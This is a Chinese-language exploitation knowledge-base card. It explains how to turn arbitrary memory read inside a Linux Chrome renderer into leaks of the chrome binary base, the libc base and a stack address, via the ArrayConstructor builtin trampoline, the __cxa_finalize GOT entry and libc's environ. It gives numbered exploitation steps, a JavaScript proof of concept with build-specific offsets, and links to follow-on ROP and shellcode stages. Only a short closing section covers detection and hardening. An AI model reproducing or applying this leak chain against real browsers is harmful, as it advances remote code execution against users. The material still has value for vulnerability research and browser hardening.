---
id: binary-pwn-browser-v8-chrome-builtin-trampoline-cxa-finalize-got-libc-environ-leak
title: Chrome 内任意读写后的地址泄露链：从 Array 构造器 Code 对象 trampoline 取 ArrayConstructor builtin 地址反推 chrome 基址，__cxa_finalize GOT 泄 libc 基址，environ 取栈地址
type: scenario
domain: binary
path: binary/pwn/browser
technique: chrome-builtin-trampoline-offset-got-cxa-finalize-libc-environ-leak
tags:
- binary
- pwn
- browser
- v8
- chrome
- info-leak
- arbitrary-read
- got
- libc
- environ
- builtin
- trampoline
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T23:07:34+08:00'
  notes: 已对照原文与图 08-09/12-22/26-27 核对：leak_ptr 与 Array_addr、Array_code_addr=readq(Array_addr+6*8)、Code 对象 0x1db14a8c821（图 08 DebugPrint、图 09 内存 0x93f11611288）、trampoline 0x1db14a8c860 的 49ba807e1401... mov r10,0x101147e80 / 41ffe2 jmp r10（图 12/13）、>>16 得 0x101147e80、IDA Buildins_ArrayConstructor 0x405C7C0（图 18）、console 输出（图 14：builtin 0x55b677f727c0、bin base 0x55b673f16000、libc base 0x7f7f5b912000、stack 0x7ffca69738d0）、vmmap（图 15/16）、__cxa_finalize GOT 0x8DDBDE8（图 19）、libc 0x43520（图 20）、environ 0x3EE098（图 21）、[stack]（图 22）、d8 的 rwxp 0x25d168e04000-0x25d168e7f000 与 libv8.so（图 26/27）均与原文/截图一致。已修正 5 处图号引用（DebugPrint 图 08、内存 图 09、GOT 图 19、libc 图 20、environ 图 21、stack 图 22）并补注 qword 图 13，同步 staging。未复现
url: /docs/binary/pwn/browser/binary-pwn-browser-v8-chrome-builtin-trampoline-cxa-finalize-got-libc-environ-leak/
draft: false
kb_aliases:
- Code 对象 +0x40 trampoline mov r10 imm64 取 builtin 地址
- ArrayConstructor builtin 减 0x405c7c0 得 chrome 基址
- __cxa_finalize GOT 减 0x43520 得 libc 基址
- libc environ 0x3ee098 取栈地址
- d8 与 chrome builtin 映射不同
- leak_ptr 对象数组与浮点数组类型混淆
---

## 一句话结论

在 Linux Chrome 渲染进程里拿到任意读（readq）后：用对象数组/浮点数组类型混淆的 leak_ptr 做 addrof，读 `Array` 构造函数对象 +0x30 的 code 指针得 Code 对象；Code 对象 +0x40 是 trampoline 第一条指令 `mov r10, imm64; jmp r10`，把读出的 qword 右移 16 位即 ArrayConstructor builtin 正文地址；减去 chrome 二进制内 `Buildins_ArrayConstructor` 的静态偏移（0x405c7c0）得 chrome 基址；再读 `.got.plt` 的 `__cxa_finalize` 槽（0x8ddbde8）得 libc 中函数地址，减 libc-2.27 的偏移 0x43520 得 libc 基址；读 libc 的 `environ`（0x3ee098）即得栈地址。

## 原理

- **addrof（leak_ptr）**：g3 为对象数组、g2 为相邻浮点数组；`leak_ptr(o){ g3[0]=o; let ptr = g2[g3_off]; g3[0]=0; return ptr.f2i(); }` —— 对象放进对象数组槽后，用 double 视图读同一槽得到按 float 解释的指针位模式，f2i 转回整数即带 tag 的 64 位地址（原文 Array_addr: 0x93f11611259）。
- **取 Code 对象**：JSFunction 对象 +0x30（第 6 个 qword）存放 Code 指针；`readq(Array_addr + 6n*8n)` 读出 0x1db14a8c821（DebugPrint 图 08：`code: 0x01db14a8c821 <Code BUILTIN ArrayConstructor>`；图 09 内存 0x93f11611288: 0x000001db14a8c821）。
- **Code 对象 trampoline**：Code 对象 +0x40（第 8 个 qword，地址 0x1db14a8c860）是 trampoline 字节：`49 ba 80 7e 14 01 01 00 00 00`（`mov r10, 0x101147e80`）后跟 `41 ff e2`（`jmp r10`），图 12。读出的 qword（图 13）为 0x00000101147e80ba49（低 16 位是 `49 ba` 两字节），`>> 16` 即 builtin 正文地址 0x101147e80（反汇编 push rbp …）。
- **d8 与 Chrome 映射不同**：d8 里 builtin 被随机映射到一段 rwxp 区域（图 26：0x25d168e04000-0x25d168e7f000 rwxp），libc 相关符号在 libv8.so（图 27）；不能拿 d8 偏移套 Chrome，原文直接到 Chrome 里写 exp（无需调试完整 chrome）。
- **Chrome 基址**：Chrome 中 Array builtin 地址 0x55b677f727c0（图 14 console）；IDA 中 `Buildins_ArrayConstructor` 位于 .text 0x405C7C0（图 18），`hex(0x55b677f727c0 - 0x55b673f16000) = 0x405c7c0`，故 `bin_base = Array_builtin_addr - 0x405c7c0`；vmmap 验证该地址在 chrome 的 r-xp 映射内（图 15/16）。
- **libc 基址**：chrome `.got.plt` 的 0x8DDBDE8 是 `__cxa_finalize` 的 GOT 项（图 19：.got.plt:00000000008DDBDE8 dq offset __cxa_finalize）；`libc_base = readq(bin_base + 0x8ddbde8) - 0x43520`（图 20：libc-2.27 中 `__cxa_finalize` 在 .text:0x43520）。
- **栈地址**：libc `.bss` 0x3EE098 为 `environ`（图 21：.bss:000000000003EE098 environ dq ?）；`stack_ptr = readq(libc_base + 0x3ee098)`，如 0x7ffca69738d0，vmmap 显示在 [stack] rw-p 区间（图 22）。
- **为什么选 __cxa_finalize**：chrome 链到 libc 的任意 GOT 项都能算 libc 基址，只要该符号在目标 libc 中的偏移已知（IDA 反汇编 libc-2.27 得 0x43520）。原文 console 输出（图 14）：Array_addr 0x3fc7c64081d1、Array_code_addr 0x399b63d0a2c1、Array builtin addr 0x55b677f727c0、bin base 0x55b673f16000、libc base 0x7f7f5b912000、stack 0x7ffca69738d0。

## 触发条件

- Linux 下 Chrome 渲染进程内已有任意地址读（本链用堆上 Float64Array 的 backing store 改写得到，见关联卡），且 JS 与 chrome 主二进制、libc 在同一进程。
- 知道目标 Chrome 二进制的精确构建：`ArrayConstructor` builtin 偏移（0x405c7c0）、`__cxa_finalize` GOT 偏移（0x8ddbde8），以及 libc 版本（libc-2.27）对应偏移（`__cxa_finalize` 0x43520、`environ` 0x3ee098）；换版本需按 IDA 重算。
- 具备 leak_ptr（对象/浮点数组类型混淆的 addrof）、readq 与 BigInt 64 位运算。
- 读取时用带 tag 的奇数地址（如 Array_addr + 6*8）会落到 addr-1 对齐处，读对象字段时按此约定传参。

## 利用步骤

1. `Array_addr = leak_ptr(Array)`（g3[0]=Array; ptr=g2[g3_off]; g3[0]=0; ptr.f2i()）。
2. `Array_code_addr = readq(Array_addr + 6n*8n)`（JSFunction +0x30 的 Code 指针）。
3. `Array_builtin_addr = readq(Array_code_addr + 8n*8n) >> 16n`（Code 对象 +0x40 trampoline 的 mov r10, imm64 目标）。
4. `bin_base = Array_builtin_addr - 0x405c7c0n`。
5. `libc_base = readq(bin_base + 0x8ddbde8n) - 0x43520n`（__cxa_finalize@got）。
6. `stack_ptr = readq(libc_base + 0x3ee098n)`（environ）。
7. 把 bin_base / libc_base / stack_ptr 交给 ROP 或写 shellcode 阶段（见关联卡）。

## PoC

```javascript
function leak_ptr(o) {
  g3[0] = o;
  let ptr = g2[g3_off];
  g3[0] = 0;
  return ptr.f2i();
}

let Array_addr = leak_ptr(Array);
let Array_code_addr = readq(Array_addr + 6n*8n);
let builtin_val = readq(Array_code_addr + 8n*8n);
let Array_builtin_addr = builtin_val >> 16n;
let bin_base = Array_builtin_addr - 0x405c7c0n;
let cxa_finalize_got = bin_base + 0x8ddbde8n;
let libc_base = readq(cxa_finalize_got) - 0x43520n;
let environ = libc_base + 0x3ee098n;
let stack_ptr = readq(environ);
```

说明：readq 为任意地址读（见关联卡）；0x405c7c0 / 0x8ddbde8 属于原文所用 Chrome 构建，0x43520 / 0x3ee098 属 libc-2.27，需按目标二进制的 IDA 反汇编重新确认。

## 变体与关联

- **同 sink 的 libc 泄露路径**：[[binary-pwn-browser-v8-arb-rw-libc-environ-stack-rop-mprotect-shellcode]]（printf GOT）、[[binary-pwn-browser-v8-array-from-oob-spray-backingstore-heap-scan-libc-environ-stack-spray-rop]]（堆 chunk 扫描 main_arena）；本卡是「builtin 地址 → 静态偏移得 chrome 基址 → GOT 项」。
- **其它 chrome 基址泄露**：[[binary-pwn-browser-v8-cve-2019-5782-arguments-length-shift-range-checkbounds-oob-arraybuffer-vtable-rop]]（HTMLDivElement vftable → chrome_child 基址，Windows）。
- **前置**：[[binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw]]（readq）；对象/浮点数组类型混淆的 addrof 亦见 [[binary-pwn-browser-v8-oob-length-overwrite-bypass-elements-map-check-addrof-fakeobj]] 等。
- **后继**：[[binary-pwn-browser-v8-retn-sled-stack-rop-mprotect-shellcode]]（栈 ROP）。
- **边界**：所有偏移与 Chrome 构建绑定；d8 环境不适用（builtin 随机映射、libc 符号在 libv8.so）；开启沙箱时渲染进程读不到这些地址（需先逃逸）。

## 检测与防御

- **检测**：渲染进程内对 JSFunction/Code 对象内存的读、对 chrome 主二进制 GOT 区的读、对 environ/栈地址的读；异常的大量 8 字节任意读序列。
- **加固**：开启 Chrome 沙箱与站点隔离；及时更新浏览器版本使静态偏移失效；CFI；限制渲染进程能访问的地址空间。
